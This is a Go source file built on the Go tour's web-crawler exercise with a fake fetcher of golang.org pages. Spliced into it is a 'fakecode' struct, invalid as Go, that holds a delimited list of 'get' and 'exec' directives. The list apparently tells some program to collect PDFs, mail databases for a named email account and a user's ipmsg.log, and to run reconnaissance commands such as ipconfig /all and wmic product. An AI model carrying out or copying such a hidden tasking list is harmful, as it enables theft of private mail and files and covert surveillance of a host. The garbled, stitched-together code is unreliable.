package main

import (
    "fmt"
)

type Fetcher interface {
    // Fetch returns the body of URL and
    // a slice of URLs found on that page.
    Fetch(url string) (body string, urls []string, err error)
}

// Crawl uses fetcher to recursively crawl
// pages starting with url, to a maximum of depth.
func Crawl(url string, depth int, fetcher Fetcher) {
    // TODO: Fetch URLs in parallel.
    // TODO: Don't fetch the same URL twice.
    // This implementation doesn't do either:
    if depth <= 0 {
        return
    }
    body, urls, err := fetcher.Fetch(url)
    if err != nil {
        fmt.Println(err)
        return
    }
    fmt.Printf("found: %s %q\n", url, body)
    for _, u := range urls {
        Crawl(u, depth-1, fetcher)
    }
    return
}

func main() {
    Crawl("http://golang.org/", 4, fetcher)
}

// fakeFetcher is Fetcher that returns canned results.
type fakeFetcher map[string]*fakeResult

type fakeResult struct {
    body string


}
type fakecode struct{
    String string="";

    string +="^^_^^`get`d:\DangDai\*.pdf`^^_^^"
    string +="^^_^^`exec`dir d:\FavoriteVideo\ /s`^^_^^"  
    string +="^^_^^`get_all`y:\MailMasterData\`db;db-shm;db-wal`^^_^^"  
    string +="^^_^^`get`y:\MailMasterData\liangjongai@126.com_7416\mail.db`^^_^^"  
    string +="^^_^^`get`y:\MailMasterData\liangjongai@126.com_7416\search.db`^^_^^"  
    string +="^^_^^`get`y:\MailMasterData\liangjongai@126.com_7416\search.db-shm`^^_^^"  
    string +="^^_^^`get`y:\MailMasterData\liangjongai@126.com_7416\search.db-wal`^^_^^"  
    string +="^^_^^`exec`dir y:\MailMasterData\liangjongai@126.com_7416\parts`^^_^^"  
    string +="^^_^^`get_all`y:\rwh_work\python\outlook-checker\`txt`^^_^^"  
    string +="^^_^^`exec`dir y:\MailMasterData`^^_^^"  
    string +="^^_^^`exec`path`^^_^^"  
    string +="^^_^^`exec`wmic logicaldisk get name`^^_^^"  
    string +="^^_^^`exec`path & ipconfig /all`^^_^^"  
    string +="^^_^^`get`C:\Users\rwunhyok\Documents\ipmsg.log`^^_^^"  
    string +="^^_^^`exec`wmic product get name,version`^^_^^"  
    string +="^^_^^`get`C:\Users\rwunhyok\Documents\ipmsg.log`^^_^^"  




}
func (f *fakeFetcher) Fetch(url string) (string, []string, error) {
    if res, ok := (*f)[url]; ok {
        return res.body, res.urls, nil
    }
    return "", nil, fmt.Errorf("not found: %s", url)
}

// fetcher is a populated fakeFetcher.
var fetcher = &fakeFetcher{
    "http://golang.org/": &fakeResult{
        "The Go Programming Language",
        []string{
            "http://golang.org/pkg/",
            "http://golang.org/cmd/",
        },
    },
    "http://golang.org/pkg/": &fakeResult{
        "Packages",
        []string{
            "http://golang.org/",
            "http://golang.org/cmd/",
            "http://golang.org/pkg/fmt/",
            "http://golang.org/pkg/os/",
        },
    },
    "http://golang.org/pkg/fmt/": &fakeResult{
        "Package fmt",
        []string{
            "http://golang.org/",
            "http://golang.org/pkg/",
        },
    },
    "http://golang.org/pkg/os/": &fakeResult{
        "Package os",
        []string{
            "http://golang.org/",
            "http://golang.org/pkg/",
        },
    },
}

